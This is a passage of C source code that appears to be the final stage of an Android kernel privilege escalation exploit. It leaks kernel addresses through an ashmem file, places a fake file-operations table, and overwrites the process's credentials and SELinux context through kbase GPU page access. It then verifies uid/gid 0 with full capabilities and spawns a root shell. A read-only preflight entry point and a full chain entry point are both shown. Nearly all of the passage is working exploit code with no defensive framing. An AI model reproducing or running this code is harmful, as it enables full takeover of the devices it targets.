           "return_ok=%d fdset_ok=%d zero_ok=%d\n",
           wctx.second_select_return, wctx.second_select_errno,
           (unsigned long long)wctx.second_select_read_words[0],
           (unsigned long long)wctx.second_select_read_words[1],
           (unsigned long long)wctx.second_select_read_words[2],
           (unsigned long long)wctx.second_select_read_words[3],
           (unsigned long long)wctx.second_select_read_words[4],
           blocked_read_result, (unsigned long long)blocked_on,
           w2_return_ok, w2_fdset_ok, w2_zero_ok);
    if (!w2_return_ok || !w2_fdset_ok || !w2_zero_ok)
        park_forever("W2_zero_write_gate");

    if (oq_begin_post_requeue_cleanup(&oq))
        park_forever("post_cleanup_phase");
    atomic_store_explicit(&wctx.go_post_cleanup, 1, memory_order_release);
    if (wait_state_exact(&wctx.stage, W_REUSE_CLEAN_EXIT, 7000) ||
        wctx.post_cleanup_unlock_return != 0 ||
        oq_wait_post_requeue_cleanup(&oq, 7000) ||
        pthread_join(wt, NULL) || pthread_join(ot, NULL) ||
        pthread_join(qt, NULL) ||
        source_word != 0 ||
        atomic_load_explicit(&target_word, memory_order_acquire) != 0 ||
        atomic_load_explicit(&chain_word, memory_order_acquire) != 0 ||
        atomic_load_explicit(&oq.o_l1_held, memory_order_acquire) != 0 ||
        atomic_load_explicit(&oq.o_l2_held, memory_order_acquire) != 0 ||
        atomic_load_explicit(&oq.q_l2_held, memory_order_acquire) != 0)
        park_forever("post_cleanup_join_gate");
    if (unpin_if_live(&access, &w_pin))
        park_forever("W_pin_unmap");

    if (!pending_signals_empty()) park_forever("pending_signal_pre_root");

    /* The parent is still shell here, so the pre-fork control socket is
     * usable.  Do not touch that socket again while the parent is in the
     * installd transition domain. */
    if (tas305_krw_parent_check_identity(broker)) {
        if (unpin_span_if_live(&access, &tasksec_span))
            park_forever("broker_precheck_unpin_tasksec");
        if (unpin_span_if_live(&access, &cred_span))
            park_forever("broker_precheck_unpin_cred");
        if (unpin_span_if_live(&access, &task_span))
            park_forever("broker_precheck_unpin_task");
        if (tas305_krw_parent_restore(broker))
            park_forever("broker_precheck_restore");
        if (kbase_page_access_adopt_restored(&access))
            park_forever("broker_precheck_adopt");
        if (kbase_page_access_finish(&access))
            park_forever("broker_precheck_finish");
        if (close(fd)) park_forever("broker_precheck_close");
        if (pthread_sigmask(SIG_SETMASK, original_sigmask, NULL))
            park_forever("broker_precheck_sigmask");
        return -1;
    }

    /* Arm the broker-side refresh waiter while both endpoints are still in
     * the shell domain.  Once root_tail_prepare changes current_sid, the
     * parent must not use the control socket or reprogram/map the ashmem fd
     * until the shell broker has completed the final cred refresh. */
    if (tas305_krw_parent_prepare_root_refresh(broker))
        park_forever("broker_refresh_prepare");

    struct root_tail_transaction root_tx = {0};
    int root_result = root_tail_prepare(
        &root_tx, &task_span, &cred_span, &tasksec_span, tc->task, tc->cred,
        tasksec, shell_sid, installd_sid, cap_mask);
    if (root_result == ROOT_TAIL_FATAL_PARTIAL)
        park_forever_quiet();
    if (root_result != ROOT_TAIL_OK) {
        int recovery_proven = root_tail_recovery_proven(&root_tx);
        if (root_result != ROOT_TAIL_RECOVERED || !recovery_proven)
            park_forever_quiet();
        if (tas305_krw_parent_cancel_root_refresh(broker))
            park_forever("root_prepare_recovered_refresh_cancel");
        if (unpin_span_if_live(&access, &tasksec_span))
            park_forever("root_prepare_recovered_unpin_tasksec");
        if (unpin_span_if_live(&access, &cred_span))
            park_forever("root_prepare_recovered_unpin_cred");
        if (unpin_span_if_live(&access, &task_span))
            park_forever("root_prepare_recovered_unpin_task");
        if (tas305_krw_parent_restore(broker))
            park_forever("root_prepare_recovered_broker_restore");
        if (kbase_page_access_adopt_restored(&access))
            park_forever("root_prepare_recovered_adopt");
        if (kbase_page_access_finish(&access))
            park_forever("root_prepare_recovered_finish");
        if (close(fd)) park_forever("root_prepare_recovered_close");
        if (pthread_sigmask(SIG_SETMASK, original_sigmask, NULL))
            park_forever("root_prepare_recovered_sigmask");
        return -1;
    }
    /* setresgid first publishes a private current cred.  The still-pinned old
     * cred is then restored to the exact shell baseline because pre-opened
     * files and Unix-socket peer credentials retain references to it. */
    if (root_tail_commit_gid_and_restore_open_cred(&root_tx) != ROOT_TAIL_OK)
        park_forever_quiet();
    /* Old open-file cred is now verified clean.  Drop only its object pins;
     * keep task and parent recovery access live for final recapture. */
    /* root_old_cred_unpin: failure retains every remaining live object and
     * parks without touching the shell-owned output channel. */
    if (unpin_span_if_live(&access, &tasksec_span) ||
        unpin_span_if_live(&access, &cred_span))
        park_forever_quiet();
    if (root_tail_commit_uid(&root_tx) != ROOT_TAIL_OK)
        park_forever_quiet();

    /* The parent is uid/gid zero but deliberately remains caps0+installd.
     * Publish the complete immutable job through the anonymous shared page;
     * this call performs no fd, socket or output operation.  The independent
     * shell broker owns the only ioctl/mmap activity in this window. */
    struct tas305_krw_root_refresh_job refresh_job = {
        .pid = (uint32_t)tc->tid,
        .task = root_tx.task,
        .old_cred = root_tx.cred,
        .old_security = root_tx.security,
        .old_tasksec = root_tx.tasksec,
        .setgid_cred = root_tx.setgid_cred,
        .final_cred = root_tx.final_cred,
        .tasksec_delta = root_tx.tasksec_delta,
        .cap_mask = root_tx.cap_mask,
        .shell_sid = root_tx.shell_sid,
        .target_sid = root_tx.target_sid,
    };
    struct tas305_krw_root_refresh_result refresh_result = {0};
    if (tas305_krw_parent_run_root_refresh(
            broker, &refresh_job, &refresh_result))
        park_forever_quiet();

    /* run_root_refresh zero is the acquire-ordered broker kernel-readback
     * proof and ends the quiet window.  Before any /proc, fresh mapping or
     * control-channel operation, bind that proof to this task using only the
     * existing task pin and syscall-visible identity state. */
    if (root_tail_accept_broker_refresh_noio(
            &root_tx, refresh_result.cred, refresh_result.security,
            refresh_result.tasksec) != ROOT_TAIL_OK ||
        !root_tx.broker_shell_proven)
        park_forever_quiet();

    struct root_tail_post_setid post_setid = {0};
    if (root_tail_verify_broker_refresh(
            &root_tx, &access, refresh_result.cred,
            refresh_result.security, refresh_result.tasksec,
            &post_setid) != ROOT_TAIL_OK ||
        !root_tx.finalized || !post_setid.verified)
        park_forever_quiet();

    /* Both the broker and parent now independently read back the same final
     * kernel objects.  This exchange is intentionally delayed until the
     * parent has already returned to shell. */
    if (tas305_krw_parent_verify_root_refresh(broker, &refresh_result))
        park_forever("broker_root_refresh_postverify");

    /* Parent and every pre-opened file credential are shell again.  This
     * second check proves that the dormant broker/control channel survived
     * the transition before any recovery mapping is detached. */
    if (tas305_krw_parent_check_identity(broker))
        park_forever("broker_postroot_identity");

    char cookie_hex[33];
    struct root_tail_shell_exec shell_exec;
    tas305_krw_cookie_hex(broker->cookie, cookie_hex);
    int control_flags = fcntl(broker->control_fd, F_GETFD);
    if (control_flags < 0 || !(control_flags & FD_CLOEXEC) ||
        root_tail_prepare_shell_exec(&shell_exec, broker->socket_name,
                                     cookie_hex))
        park_forever("root_shell_supervisor_prepare");

    /* Detach only after kernel-memory readback, capget and current-context
     * verification all agree on uid/gid 0 + full caps + shell SID. */
    if (unpin_span_if_live(&access, &post_setid.tasksec_span) ||
        unpin_span_if_live(&access, &post_setid.cred_span) ||
        unpin_span_if_live(&access, &task_span) ||
        kbase_page_access_detach_unrestored(&access) || close(fd))
        park_forever("root_mapping_detach");
    if (tas305_krw_parent_arm(broker))
        park_forever("krw_broker_arm");
    if (!pending_signals_empty()) {
        if (tas305_krw_parent_drop_lifeline_and_wait(broker))
            park_forever("pending_signal_restore_unproven");
        park_forever("pending_signal_pre_exec");
    }
    if (pthread_sigmask(SIG_SETMASK, original_sigmask, NULL)) {
        if (tas305_krw_parent_drop_lifeline_and_wait(broker))
            park_forever("signal_mask_restore_unproven");
        park_forever("signal_mask_restore");
    }

    pid_t shell_pid = fork();
    if (shell_pid < 0) {
        if (tas305_krw_parent_drop_lifeline_and_wait(broker))
            park_forever("root_shell_fork_restore_unproven");
        park_forever("root_shell_fork");
    }
    if (shell_pid == 0) {
        if (close(broker->control_fd)) _exit(127);
        root_tail_exec_shell(&shell_exec);
    }

    int shell_status = 0;
    pid_t observed;
    do observed = waitpid(shell_pid, &shell_status, 0);
    while (observed < 0 && errno == EINTR);
    if (observed != shell_pid) {
        if (tas305_krw_parent_drop_lifeline_and_wait(broker))
            park_forever("root_shell_wait_restore_unproven");
        park_forever("root_shell_wait");
    }
    if (tas305_krw_parent_drop_lifeline_and_wait(broker))
        park_forever("krw_broker_restore_unproven");

    if (WIFEXITED(shell_status)) _exit(WEXITSTATUS(shell_status));
    if (WIFSIGNALED(shell_status))
        _exit(128 + WTERMSIG(shell_status));
    _exit(125);
}

int tas305_final_chain_readonly_preflight(void) {
    int expected = 0;
    if (!atomic_compare_exchange_strong_explicit(
            &readonly_preflight_entered, &expected, 1, memory_order_acq_rel,
            memory_order_acquire))
        return 2;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (prctl(PR_SET_NAME, "GL305RO", 0, 0, 0)) return 2;

    char boot_before[64] = {0}, boot_after[64] = {0};
    if (exact_target_preflight(boot_before)) return 2;

    char ashmem_path[256] = {0};
    int fd = open_target_ashmem(ashmem_path);
    if (fd < 0) return 1;

    struct ashmem_perf_leak first = {0}, second = {0};
    if (leak_ashmem_area_and_text(fd, &first) ||
        leak_ashmem_area_and_text(fd, &second) ||
        first.text_base != second.text_base || first.file != second.file ||
        first.area != second.area || !tas305_kernel_ptr(first.text_base) ||
        (first.text_base & 0xfffU) || !tas305_kernel_ptr(first.file) ||
        !tas305_kernel_ptr(first.area) || (first.area & 7U)) {
        close(fd);
        return 1;
    }

    g_text_base = first.text_base;
    uint64_t fake_fops = first.area + KBASE_FAKE_FOPS_AREA_OFF_LOCAL;
    if (!tas305_kernel_ptr(fake_fops) || (fake_fops & 7U)) {
        close(fd);
        return 1;
    }

    struct taskcred_snapshot tc = {0};
    uint64_t tasksec = 0, cap_mask = 0;
    unsigned last_cap = 0;
    if (1) {
          struct taskcred_snapshot tcp = {0};
          int rcp = capture_taskcred(&tcp);
          fprintf(stderr,
                  "DBG_TC rc=%d tid=%u getpid=%d cred=0x%016llx real_cred=0x%016llx "
                  "capbase=%llu\n",
                  rcp, tcp.tid, (int)getpid(), (unsigned long long)tcp.cred,
                  (unsigned long long)tcp.real_cred, (unsigned long long)tcp.cap_effective_baseline);
      }
    if (capture_taskcred(&tc) || tc.tid != getpid() ||
        tc.cred != tc.real_cred || tc.cap_effective_baseline != 0 ||
        capture_current_tasksec(&tasksec)) {
        puts("READONLY_PREFLIGHT_EVIDENCE_GATE prereq=failed");
        close(fd);
        return 1;
    }

    int cap_result = root_tail_discover_cap_mask(&cap_mask, &last_cap);
    int model_result = kbase_mmap_bridge_model_selftest();
    int boot_result = read_boot_id(boot_after);
    int boot_match = !boot_result && !strcmp(boot_before, boot_after);

    printf("READONLY_PREFLIGHT_BIND ashmem=%s text=0x%016llx "
           "file=0x%016llx area=0x%016llx fake_fops=0x%016llx\n",
           ashmem_path, (unsigned long long)first.text_base,
           (unsigned long long)first.file, (unsigned long long)first.area,
           (unsigned long long)fake_fops);
    printf("READONLY_PREFLIGHT_EVIDENCE task=0x%016llx "
           "cred=0x%016llx tasksec=0x%016llx cap_ret=%d "
           "cap_mask=0x%016llx last_cap=%u model_ret=%d boot_ret=%d "
           "boot_match=%d boot=%s\n",
           (unsigned long long)tc.task, (unsigned long long)tc.cred,
           (unsigned long long)tasksec, cap_result,
           (unsigned long long)cap_mask, last_cap, model_result, boot_result,
           boot_match, boot_after);

    int close_result = close(fd);
    if (cap_result || model_result || !boot_match || close_result) return 1;

    puts("READONLY_PREFLIGHT_RESULT status=PASS kernel_memory_write=0 "
         "broker_spawned=0 carrier_started=0 persistent_file_write=0");
    return 0;
}

int tas305_final_chain_entry(void) {
    int expected = 0;
    if (!atomic_compare_exchange_strong_explicit(
            &final_chain_entered, &expected, 1, memory_order_acq_rel,
            memory_order_acquire))
        return 2;
    setvbuf(stdout, NULL, _IONBF, 0);
    if (prctl(PR_SET_NAME, "GL305LOCAL", 0, 0, 0)) return 2;
    char boot_before[64] = {0}, boot_after[64] = {0};
    if (exact_target_preflight(boot_before)) return 2;

    char ashmem_path[256] = {0};
    int fd = open_target_ashmem(ashmem_path);
    if (fd < 0) return 1;
    struct ashmem_perf_leak first = {0}, second = {0};
    if (leak_ashmem_area_and_text(fd, &first) ||
        leak_ashmem_area_and_text(fd, &second) ||
        first.text_base != second.text_base || first.file != second.file ||
        first.area != second.area || !tas305_kernel_ptr(first.text_base) ||
        (first.text_base & 0xfffU) || !tas305_kernel_ptr(first.file) ||
        !tas305_kernel_ptr(first.area) || (first.area & 7U)) {
        close(fd);
        return 1;
    }
    g_text_base = first.text_base;
    first.fake_fops = first.area + KBASE_FAKE_FOPS_AREA_OFF_LOCAL;
    if (!tas305_kernel_ptr(first.fake_fops) || (first.fake_fops & 7U)) {
        close(fd);
        return 1;
    }
    printf("FINAL_BIND ashmem=%s text=0x%016llx file=0x%016llx "
           "area=0x%016llx fake_fops=0x%016llx\n",
           ashmem_path, (unsigned long long)first.text_base,
           (unsigned long long)first.file, (unsigned long long)first.area,
           (unsigned long long)first.fake_fops);

    struct taskcred_snapshot tc = {0};
    uint64_t tasksec = 0, cap_mask = 0;
    unsigned last_cap = 0;
    uint32_t shell_sid = 0, installd_sid = 0;
    if (1) {
          struct taskcred_snapshot tcp = {0};
          int rcp = capture_taskcred(&tcp);
          fprintf(stderr,
                  "DBG_TC rc=%d tid=%u getpid=%d cred=0x%016llx real_cred=0x%016llx "
                  "capbase=%llu\n",
                  rcp, tcp.tid, (int)getpid(), (unsigned long long)tcp.cred,
                  (unsigned long long)tcp.real_cred, (unsigned long long)tcp.cap_effective_baseline);
      }
    if (capture_taskcred(&tc) || tc.tid != getpid() ||
        tc.cred != tc.real_cred || tc.cap_effective_baseline != 0 ||
        capture_current_tasksec(&tasksec) ||
        resolve_policy_sid(SHELL_CONTEXT_LOCAL, &shell_sid) ||
        resolve_policy_sid(TAS305_ESCALATION_CONTEXT, &installd_sid) ||
        !shell_sid || !installd_sid || shell_sid == installd_sid) {
        puts("FINAL_EVIDENCE_GATE prereq=failed");
        close(fd);
        return 1;
    }
    int cap_result = root_tail_discover_cap_mask(&cap_mask, &last_cap);
    printf("FINAL_CAP_GATE ret=%d mask=0x%016llx last_cap=%u\n",
           cap_result, (unsigned long long)cap_mask, last_cap);
    if (cap_result) {
        close(fd);
        return 1;
    }
    int model_result = kbase_mmap_bridge_model_selftest();
    printf("FINAL_MMAP_MODEL_GATE ret=%d\n", model_result);
    if (model_result) {
        close(fd);
        return 1;
    }
    int boot_result = read_boot_id(boot_after);
    int boot_match = !boot_result && !strcmp(boot_before, boot_after);
    printf("FINAL_BOOT_GATE read_ret=%d match=%d\n", boot_result,
           boot_match);
    if (!boot_match) {
        close(fd);
        return 1;
    }
    printf("FINAL_EVIDENCE task=0x%016llx cred=0x%016llx "
           "tasksec=0x%016llx shell_sid=%u installd_sid=%u last_cap=%u\n",
           (unsigned long long)tc.task, (unsigned long long)tc.cred,
           (unsigned long long)tasksec, shell_sid, installd_sid, last_cap);

    struct kbase_mmap_plan recovery_plan;
    if (kbase_page_access_preseed(fd, first.area, first.file,
                                  first.text_base, &recovery_plan)) {
        close(fd);
        return 1;
    }
    sigset_t block_mask, original_sigmask;
    if (sigfillset(&block_mask) ||
        pthread_sigmask(SIG_SETMASK, &block_mask, &original_sigmask) ||
        !pending_signals_empty()) {
        close(fd);
        return 1;
    }
    struct tas305_krw_parent broker;
    if (tas305_krw_broker_spawn(&broker, fd, first.area, first.file,
                                first.text_base, &recovery_plan)) {
        (void)pthread_sigmask(SIG_SETMASK, &original_sigmask, NULL);
        close(fd);
        return 1;
    }
    int result = run_two_write_chain(
        fd, &first, &tc, tasksec, shell_sid, installd_sid, cap_mask,
        &recovery_plan, &original_sigmask, &broker);
    if (result != 0) {
        if (broker.pid > 0) {
            if (broker.stage == TAS305_KRW_STAGE_UNARMED) {
                if (tas305_krw_parent_abort_original(&broker))
                    park_forever("broker_abort_original");
            } else if (broker.stage == TAS305_KRW_STAGE_RECOVERY_READY) {
                if (tas305_krw_parent_restore(&broker))
                    park_forever("broker_restore_error");
            }
        }
        errno = 0;
        if (close(fd) && errno != EBADF) return 1;
        (void)pthread_sigmask(SIG_SETMASK, &original_sigmask, NULL);
        return 1;
    }
    return 0;
}
